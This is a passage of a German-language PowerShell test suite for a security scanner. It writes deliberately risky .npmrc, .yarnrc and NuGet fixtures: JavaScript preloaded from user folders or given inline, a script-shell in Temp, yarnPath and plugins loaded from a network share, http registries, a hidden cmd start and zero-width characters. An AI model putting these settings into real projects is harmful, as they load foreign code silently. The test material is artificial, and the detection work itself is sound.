        Assert-WaechterGleichExakt 'DateiBereinigen' ([string]$mittel.Aktion.Typ) 'Aktion: Eintrag entfernen'
        Assert-WaechterWahr ($null -ne $info) 'fremde https-Quelle: Info'
        Assert-WaechterFalsch ([string]$info.Wert).Contains('203.0.113.10') ('Info nennt nur die fremde https-Quelle: ' + $info.Wert)
        $nl = Get-TestProjekteFunde -Funde $scan.Funde -Pfad $netz
        Assert-WaechterGleich 2 $nl.Count ('http und Freigabe ohne <clear/>: ' + (Get-TestProjekteUebersicht -Funde $nl))
        $artNetz = [System.Collections.Generic.List[string]]::new()
        foreach ($x in $nl) {
            Assert-WaechterGleichExakt 'Mittel' ([string]$x.Schwere) ('Schwere ' + $x.Name)
            foreach ($ind in @($x.Indikatoren)) { $artNetz.Add([string]$ind) }
        }
        Assert-WaechterEnthaelt $artNetz.ToArray() 'nuget-quelle-http' 'Indikator http ohne <clear/>'
        Assert-WaechterEnthaelt $artNetz.ToArray() 'nuget-quelle-netzwerk' 'Indikator Freigabe'
        $zl = Get-TestProjekteFunde -Funde $scan.Funde -Pfad $zugang
        $pw = $null
        foreach ($x in $zl) {
            if ([Array]::IndexOf([string[]]@($x.Indikatoren), 'nuget-klartext-passwort') -ge 0) { $pw = $x }
            $alles = [string]$x.Titel + '|' + [string]$x.Beschreibung + '|' + [string]$x.Wert + '|' + [string]$x.Empfehlung + '|' + [string]$x.Name + '|' + (ConvertTo-Json -InputObject $x.Daten -Depth 6 -Compress)
            Assert-WaechterFalsch $alles.Contains($geheim) ('Passwort erscheint nicht im Fund: ' + $x.Titel)
        }
        Assert-WaechterWahr ($null -ne $pw) ('ClearTextPassword gemeldet: ' + (Get-TestProjekteUebersicht -Funde $zl))
        Assert-WaechterGleichExakt 'Mittel' ([string]$pw.Schwere) 'ClearTextPassword Mittel'
        Assert-WaechterGleich 8 $pw.Zeile 'Zeile ClearTextPassword'
        Assert-WaechterGleichExakt 'Firma Feed ClearTextPassword' ([string]$pw.Name) 'Name aus dem Elementnamen (_x0020_ = Leerzeichen)'
        Assert-WaechterGleichExakt 'ClearTextPassword (Wert wird nicht angezeigt)' ([string]$pw.Wert) 'Wert ohne Passwort'
        Assert-WaechterGleich 2 $zl.Count ('Passwort Mittel und fremde https-Quelle Info: ' + (Get-TestProjekteUebersicht -Funde $zl))
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $ohnePw).Count 'leeres Passwort und Passwort aus gesetzter Umgebungsvariable still'
        $al = @(Get-TestProjekteFunde -Funde $scan.Funde -Pfad $aus)
        Assert-WaechterGleich 1 $al.Count ('abgeschaltete http-Quelle: ' + (Get-TestProjekteUebersicht -Funde $al))
        Assert-WaechterGleichExakt 'Info' ([string]$al[0].Schwere) 'abgeschaltet: hoechstens Info'
        Assert-WaechterWahr ([string]$al[0].Wert).Contains('(abgeschaltet)') ('Info nennt die abgeschaltete Quelle: ' + $al[0].Wert)
        $hl = @(Get-TestProjekteFunde -Funde $scan.Funde -Pfad $halbAus)
        Assert-WaechterGleich 1 $hl.Count ('value="True": ' + (Get-TestProjekteUebersicht -Funde $hl))
        Assert-WaechterGleichExakt 'Mittel' ([string]$hl[0].Schwere) 'value="True" schaltet nicht sicher ab: Mittel'
        $ul = @(Get-TestProjekteFunde -Funde $scan.Funde -Pfad $unterName)
        Assert-WaechterGleich 1 $ul.Count ('*.localhost: ' + (Get-TestProjekteUebersicht -Funde $ul))
        Assert-WaechterGleichExakt 'Mittel' ([string]$ul[0].Schwere) '*.localhost ueber http: Mittel'
        Assert-WaechterEnthaelt $ul[0].Indikatoren 'nuget-quelle-http' 'Indikator *.localhost'
        $kk = New-WaechterKontext -Modus KomplettScan -ProjektPfade @($u.Projekt) -DatenOrdner $u.Daten -KeineFragen
        $komplett = Invoke-TestProjekteScan -Umgebung $u -Kontext $kk
        foreach ($p in @($ip, $http, $fremd, $netz, $zugang)) {
            Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $komplett.Funde -Pfad $p).Count ('KomplettScan: kein Fund fuer ' + $p)
            Assert-WaechterFalsch (Test-WaechterGemeldet -Kontext $kk -Art Datei -Schluessel $p -Schwere 'Info') ('KomplettScan: nicht als gemeldet eingetragen: ' + $p)
        }
        $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $f) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung: ' + $r.Text)
        $neu = [System.IO.File]::ReadAllText($ip)
        Assert-WaechterFalsch $neu.Contains('203.0.113.10') 'Eintrag entfernt'
        Assert-WaechterWahr $neu.Contains('<clear />') 'Rest bleibt'
        $nach = Invoke-TestProjekteScan -Umgebung $u
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $nach.Funde -Pfad $ip).Count 'Nachscan ohne Fund'
    } finally {
        [System.Environment]::SetEnvironmentVariable($pwVar, $null, [System.EnvironmentVariableTarget]::Process)
        Remove-WaechterTestOrdner -Pfad $u.Wurzel
    }
}

Register-WaechterTest -Gruppe 'Projekte' -Name '.npmrc: Registry ueber http oder nackte IP Niedrig (Zeile entfernen), fremde https-Registry Info; registry.npmjs.org, localhost und Kommentar still' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $unsicher = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.npmrc' -Zeilen @('registry=http://203.0.113.10/npm/', 'always-auth=false')
        $fremd = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'firma\.npmrc' -Zeilen @('registry=https://example.invalid/npm/', '@firma:registry=https://npm.pkg.github.com', '//npm.pkg.github.com/:_authToken=${NPM_TOKEN}')
        $gut = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'gut\.npmrc' -Zeilen @('ignore-scripts=true', 'audit=true', 'registry=https://registry.npmjs.org/', '# registry=http://203.0.113.10/', '@lokal:registry=http://localhost:4873/', "@zitat:registry='https://registry.npmjs.org/'")
        $zitat = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'zitat\.npmrc' -Zeilen @("registry='http://203.0.113.10/npm/'")
        $json = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'json\.npmrc' -Zeilen @(('registry="' + [char]92 + 'u0068ttp://203.0.113.10/npm/"'))
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $f = Get-TestProjekteFund -Funde $scan.Funde -Pfad $unsicher -Kategorie 'Paket-Skript'
        Assert-WaechterGleichExakt 'Niedrig' $f.Schwere 'http auf nackter IP'
        Assert-WaechterGleich 1 $f.Zeile 'Zeile'
        Assert-WaechterEnthaelt $f.Indikatoren 'npm-quelle-http' 'Indikator'
        $i = Get-TestProjekteFund -Funde $scan.Funde -Pfad $fremd -Kategorie 'Paket-Skript'
        Assert-WaechterGleichExakt 'Info' $i.Schwere 'Firmen-Registries: Info'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $gut).Count 'registry.npmjs.org (auch in Anfuehrungszeichen), Kommentar und localhost still'
        $q = Get-TestProjekteFund -Funde $scan.Funde -Pfad $zitat -Kategorie 'Paket-Skript'
        Assert-WaechterGleichExakt 'Niedrig' $q.Schwere 'http in einfachen Anfuehrungszeichen'
        Assert-WaechterEnthaelt $q.Indikatoren 'npm-quelle-http' 'Indikator (Anfuehrungszeichen)'
        $j = Get-TestProjekteFund -Funde $scan.Funde -Pfad $json -Kategorie 'Paket-Skript'
        Assert-WaechterGleichExakt 'Niedrig' $j.Schwere 'http als JSON-Text in doppelten Anfuehrungszeichen'
        $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $f) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung: ' + $r.Text)
        Assert-TestProjekteText ('always-auth=false' + "`r`n") ([System.IO.File]::ReadAllText($unsicher)) 'nur die Registry-Zeile entfernt'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name '.npmrc node-options und script-shell: Benutzerordner oder Code im Wert Hoch, offener Debug-Anschluss Mittel, uebliche Werte still' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $p = $u.Projekt
        $vorab = Write-TestProjekteDatei -Ordner $p -Name 'benutzer\.npmrc' -Zeilen @('audit=false', 'node-options=--require ${APPDATA}/npm-cache/vorab.js', 'fund=false')
        $inline = Write-TestProjekteDatei -Ordner $p -Name 'inline\.npmrc' -Zeilen @('node-options="--import data:text/javascript,console.log(1)"')
        $inspect = Write-TestProjekteDatei -Ordner $p -Name 'inspect\.npmrc' -Zeilen @('node-options=--inspect=0.0.0.0:9229 --max-old-space-size=4096')
        $eigen = Write-TestProjekteDatei -Ordner $p -Name 'eigen\.npmrc' -Zeilen @('node-options=--require ./werkzeug/vorab.txt')
        $eigenZiel = Write-TestProjekteDatei -Ordner $p -Name 'eigen\werkzeug\vorab.txt' -Zeilen (Get-TestProjekteJsKind)
        $shellBenutzer = Write-TestProjekteDatei -Ordner $p -Name 'shell-benutzer\.npmrc' -Zeilen @('script-shell=${LOCALAPPDATA}\Temp\sh.exe')
        $shellProjekt = Write-TestProjekteDatei -Ordner $p -Name 'shell-projekt\.npmrc' -Zeilen @('script-shell=./werkzeug/sh.cmd')
        $shellName = Write-TestProjekteDatei -Ordner $p -Name 'shell-name\.npmrc' -Zeilen @('script-shell=hilfe')
        $gut = Write-TestProjekteDatei -Ordner $p -Name 'gut\.npmrc' -Zeilen @(
            'script-shell=C:\Program Files\Git\bin\bash.exe'
            'script-shell=/bin/bash'
            'script-shell=pwsh'
            'node-options=--max-old-space-size=4096 --openssl-legacy-provider'
            'node-options=--require ts-node/register'
            'node-options=--max-old-space-size=4096 # --require /tmp/vorab.js'
            '; node-options=--require ${APPDATA}/vorab.js'
        )
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $f = Get-TestProjekteFund -Funde $scan.Funde -Pfad $vorab -Kategorie 'Paket-Skript'
        Assert-WaechterGleichExakt 'Hoch' $f.Schwere 'node-options laedt eine Datei aus dem Benutzerordner'
        Assert-WaechterGleich 2 $f.Zeile 'Zeile'
        Assert-WaechterEnthaelt $f.Indikatoren 'npm-node-options' 'Indikator npm-node-options'
        Assert-WaechterEnthaelt $f.Indikatoren 'start-benutzerpfad' 'Indikator Benutzerpfad'
        $i = Get-TestProjekteFund -Funde $scan.Funde -Pfad $inline -Kategorie 'Paket-Skript'
        Assert-WaechterGleichExakt 'Hoch' $i.Schwere 'Code direkt im Wert (doppelte Anfuehrungszeichen wie npm gelesen)'
        Assert-WaechterEnthaelt $i.Indikatoren 'node-vorladen-inline' 'Indikator inline'
        $d = Get-TestProjekteFund -Funde $scan.Funde -Pfad $inspect -Kategorie 'Paket-Skript'
        Assert-WaechterGleichExakt 'Mittel' $d.Schwere 'offener Debug-Anschluss'
        Assert-WaechterEnthaelt $d.Indikatoren 'node-inspect-offen' 'Indikator Debug-Anschluss'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $eigen).Count 'Datei im Projekt: kein Fund an der .npmrc'
        $e = Get-TestProjekteFund -Funde $scan.Funde -Pfad $eigenZiel -Kategorie 'Skriptdatei'
        Assert-WaechterGleichExakt '.js' ([string]$e.Daten.GeladenAls) 'vorab.txt als JavaScript geprueft'
        Assert-WaechterWahr (([string]$e.Daten.GeladenVon).EndsWith('.npmrc', [System.StringComparison]::OrdinalIgnoreCase)) ('geladen von: ' + $e.Daten.GeladenVon)
        $sb = Get-TestProjekteFund -Funde $scan.Funde -Pfad $shellBenutzer -Kategorie 'Paket-Skript'
        Assert-WaechterGleichExakt 'Hoch' $sb.Schwere 'script-shell im Benutzer-/Temp-Ordner'
        Assert-WaechterEnthaelt $sb.Indikatoren 'npm-script-shell' 'Indikator script-shell'
        Assert-WaechterGleichExakt 'Mittel' (Get-TestProjekteFund -Funde $scan.Funde -Pfad $shellProjekt -Kategorie 'Paket-Skript').Schwere 'script-shell aus dem Projekt'
        Assert-WaechterGleichExakt 'Mittel' (Get-TestProjekteFund -Funde $scan.Funde -Pfad $shellName -Kategorie 'Paket-Skript').Schwere 'unbekannter Programmname (Suche auch im Projektordner)'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $gut).Count ('still: ' + (Get-TestProjekteUebersicht -Funde (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $gut)))
        $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $f) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung: ' + $r.Text)
        Assert-TestProjekteText ('audit=false' + "`r`n" + 'fund=false' + "`r`n") ([System.IO.File]::ReadAllText($vorab)) 'nur die Zeile mit node-options entfernt'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name '.yarnrc und .yarnrc.yml: yarnPath im Netzwerk oder Benutzerordner und Plugin im Netzwerk Hoch, Paketquelle ueber http Niedrig, .yarn/releases still' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $p = $u.Projekt
        $o = [System.StringComparison]::Ordinal
        $netz = Write-TestProjekteDatei -Ordner $p -Name 'netz\.yarnrc.yml' -Zeilen @('nodeLinker: node-modules', 'yarnPath: "\\\\server.invalid\\freigabe\\yarn.cjs"  # Version 4')
        $benutzer = Write-TestProjekteDatei -Ordner $p -Name 'benutzer\.yarnrc' -Zeilen @('# Yarn 1', 'yarn-path "${APPDATA}/yarn/releases/yarn.js"', 'network-timeout 600000')
        $ausserhalb = Write-TestProjekteDatei -Ordner $p -Name 'ausserhalb\.yarnrc.yml' -Zeilen @('yarnPath: Q:/werkzeug/yarn.cjs')
        $variable = Write-TestProjekteDatei -Ordner $p -Name 'variable\.yarnrc.yml' -Zeilen @('yarnPath: ''${YARN_HOME}/yarn.cjs''')
        $eigen = Write-TestProjekteDatei -Ordner $p -Name 'eigen\.yarnrc.yml' -Zeilen @('yarnPath: ./werkzeug/start.txt')
        $eigenZiel = Write-TestProjekteDatei -Ordner $p -Name 'eigen\werkzeug\start.txt' -Zeilen (Get-TestProjekteJsKind)
        $plugin = Write-TestProjekteDatei -Ordner $p -Name 'plugin\.yarnrc.yml' -Zeilen @(
            'plugins:'
            '  - path: .yarn/plugins/@yarnpkg/plugin-typescript.cjs'
            '    spec: "@yarnpkg/plugin-typescript"'
            '  - //server.invalid/freigabe/plugin.cjs'
        )
        $quelle = Write-TestProjekteDatei -Ordner $p -Name 'quelle\.yarnrc.yml' -Zeilen @(
            'npmRegistryServer: "http://203.0.113.10/npm/"'
            'npmScopes:'
            '  firma:'
            '    npmRegistryServer: ''http://203.0.113.11/npm/'''
        )
        $klassik = Write-TestProjekteDatei -Ordner $p -Name 'klassik\.yarnrc' -Zeilen @('registry "http://203.0.113.10/npm/"')
        $fremd = Write-TestProjekteDatei -Ordner $p -Name 'fremd\.yarnrc.yml' -Zeilen @('npmRegistryServer: "https://npm.example.invalid"', 'npmScopes:', '  firma:', '    npmRegistryServer: "https://npm.pkg.github.com"')
        $gut = Write-TestProjekteDatei -Ordner $p -Name 'gut\.yarnrc.yml' -Zeilen @(
            '# Yarn 4'
            'yarnPath: .yarn/releases/yarn-4.5.0.cjs'
            'nodeLinker: node-modules'
            'npmRegistryServer: "https://registry.yarnpkg.com"'
            'enableTelemetry: false'
            'plugins:'
            '  - path: .yarn/plugins/@yarnpkg/plugin-workspace-tools.cjs'
            '    spec: "@yarnpkg/plugin-workspace-tools"'
            '# yarnPath: //server.invalid/freigabe/yarn.cjs'
            'packageExtensions:'
            '  "paket@*":'
            '    dependencies:'
            '      yarnPath: "1.0.0"'
        )
        $gutKlassik = Write-TestProjekteDatei -Ordner $p -Name 'gut-klassik\.yarnrc' -Zeilen @(
            'yarn-path ".yarn/releases/yarn-1.22.22.cjs"'
            'registry "https://registry.npmjs.org"'
            '"@lokal:registry" "http://localhost:4873"'
            '# yarn-path "${APPDATA}/y.js"'
        )
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $n = Get-TestProjekteFund -Funde $scan.Funde -Pfad $netz -Kategorie 'Paket-Skript'
        Assert-WaechterGleichExakt 'Hoch' $n.Schwere 'yarnPath im Netzwerk'
        Assert-WaechterGleich 2 $n.Zeile 'Zeile'
        Assert-WaechterEnthaelt $n.Indikatoren 'yarn-pfad' 'Indikator yarn-pfad'
        Assert-WaechterEnthaelt $n.Indikatoren 'start-netzwerk' 'Indikator Netzwerk'
        $b = Get-TestProjekteFund -Funde $scan.Funde -Pfad $benutzer -Kategorie 'Paket-Skript'
        Assert-WaechterGleichExakt 'Hoch' $b.Schwere 'yarn-path (Yarn 1) im Benutzerordner'
        Assert-WaechterEnthaelt $b.Indikatoren 'start-benutzerpfad' 'Indikator Benutzerpfad'
        Assert-WaechterGleichExakt 'Mittel' (Get-TestProjekteFund -Funde $scan.Funde -Pfad $ausserhalb -Kategorie 'Paket-Skript').Schwere 'yarnPath ausserhalb des Projekts'
        Assert-WaechterGleichExakt 'Mittel' (Get-TestProjekteFund -Funde $scan.Funde -Pfad $variable -Kategorie 'Paket-Skript').Schwere 'yarnPath hinter einer Variablen'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $eigen).Count 'Datei im Projekt: kein Fund an der .yarnrc.yml'
        $e = Get-TestProjekteFund -Funde $scan.Funde -Pfad $eigenZiel -Kategorie 'Skriptdatei'
        Assert-WaechterGleichExakt '.js' ([string]$e.Daten.GeladenAls) 'start.txt als JavaScript geprueft'
        Assert-WaechterWahr (([string]$e.Daten.GeladenVon).EndsWith('.yarnrc.yml', [System.StringComparison]::OrdinalIgnoreCase)) ('geladen von: ' + $e.Daten.GeladenVon)
        $pl = Get-TestProjekteFund -Funde $scan.Funde -Pfad $plugin -Kategorie 'Paket-Skript'
        Assert-WaechterGleichExakt 'Hoch' $pl.Schwere 'Plugin im Netzwerk'
        Assert-WaechterGleich 4 $pl.Zeile 'Plugin: Zeile des Listeneintrags'
        Assert-WaechterEnthaelt $pl.Indikatoren 'yarn-plugin' 'Indikator yarn-plugin'
        Assert-WaechterWahr ($null -eq $pl.Aktion -or [string]::Equals([string]$pl.Aktion.Typ, 'Keine', $o)) ('Plugin ohne Aktion: ' + [string]$pl.Aktion.Typ)
        $qs = Get-TestProjekteFunde -Funde $scan.Funde -Pfad $quelle
        Assert-WaechterGleich 2 $qs.Count ('zwei Quellen ueber http: ' + (Get-TestProjekteUebersicht -Funde $qs))
        foreach ($q in $qs) {
            Assert-WaechterGleichExakt 'Niedrig' $q.Schwere ('http-Quelle Zeile ' + $q.Zeile)
            Assert-WaechterEnthaelt $q.Indikatoren 'yarn-quelle-http' ('Indikator Zeile ' + $q.Zeile)
            $ohne = ($null -eq $q.Aktion -or [string]::Equals([string]$q.Aktion.Typ, 'Keine', $o))
            Assert-WaechterGleich ($q.Zeile -eq 4) $ohne ('Aktion nur ganz links (Zeile ' + $q.Zeile + ')')
        }
        $k = Get-TestProjekteFund -Funde $scan.Funde -Pfad $klassik -Kategorie 'Paket-Skript'
        Assert-WaechterGleichExakt 'Niedrig' $k.Schwere 'registry (Yarn 1) ueber http'
        Assert-WaechterGleichExakt 'Info' (Get-TestProjekteFund -Funde $scan.Funde -Pfad $fremd -Kategorie 'Paket-Skript').Schwere 'fremde Quellen: ein Info-Fund'
        foreach ($g in @($gut, $gutKlassik)) {
            Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $g).Count ('still: ' + (Get-TestProjekteUebersicht -Funde (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $g)))
        }
        $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $b) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung .yarnrc: ' + $r.Text)
        Assert-TestProjekteText ('# Yarn 1' + "`r`n" + 'network-timeout 600000' + "`r`n") ([System.IO.File]::ReadAllText($benutzer)) 'nur die Zeile mit yarn-path entfernt'
        $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $n) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung .yarnrc.yml: ' + $r.Text)
        Assert-TestProjekteText ('nodeLinker: node-modules' + "`r`n") ([System.IO.File]::ReadAllText($netz)) 'nur die Zeile mit yarnPath entfernt'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Korpuspaare zu den Ausnahmen: verstecktes eigenes Programm still, cmd versteckt Mittel; PHP-Nowdoc/Heredoc und JS-Regex-Literal still, Code Mittel' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $zwnj = [string][char]0x200C
        $versteckt = Join-WaechterTestText @('-Window', 'Style Hid', 'den')
        $eigen = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'bauen.ps1' -Zeilen @('$ziel = "$PSScriptRoot\bin\Release\Loader.exe"', ('Start-Process -FilePath $ziel ' + $versteckt))
        $cmd = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'starten.ps1' -Zeilen @(("Start-Process cmd -ArgumentList '/c echo test' " + $versteckt))
        $nowdoc = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'Text.php' -Zeilen @('<?php', '$t = <<<''EOT''', ('a' + $zwnj + 'b'), 'EOT;', '$h = <<<EOT', ('c' + $zwnj + 'd'), 'EOT;')
        $phpCode = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'Code.php' -Zeilen @('<?php', ('$a' + $zwnj + 'b = 1;'))
        $regex = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'regex.js' -Zeilen @(('const r = /a' + $zwnj + 'b/g;'), 'const s = r.test("x");')
        $division = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'division.js' -Zeilen @('const a = 4, b = 2, c = 1;', ('const x = a / b' + $zwnj + ' / c;'))
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $eigen).Count 'eigenes Programm versteckt starten: kein Skript-Interpreter'
        $c = Get-TestProjekteFund -Funde $scan.Funde -Pfad $cmd -Kategorie 'Skriptdatei'
        Assert-WaechterGleichExakt 'Mittel' $c.Schwere 'cmd versteckt gestartet'
        Assert-WaechterEnthaelt $c.Indikatoren 'versteckt-gestartet' 'Indikator'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $nowdoc).Count 'U+200C in Nowdoc und Heredoc (Zeichenkette)'
        $p = Get-TestProjekteFund -Funde $scan.Funde -Pfad $phpCode -Kategorie 'Unsichtbare Zeichen'
        Assert-WaechterGleichExakt 'Mittel' $p.Schwere 'U+200C im PHP-Code'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $regex).Count 'U+200C im Regex-Literal (Zeichenkette)'
        $d = Get-TestProjekteFund -Funde $scan.Funde -Pfad $division -Kategorie 'Unsichtbare Zeichen'
        Assert-WaechterGleichExakt 'Mittel' $d.Schwere 'U+200C zwischen zwei Divisionen ist Code'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}
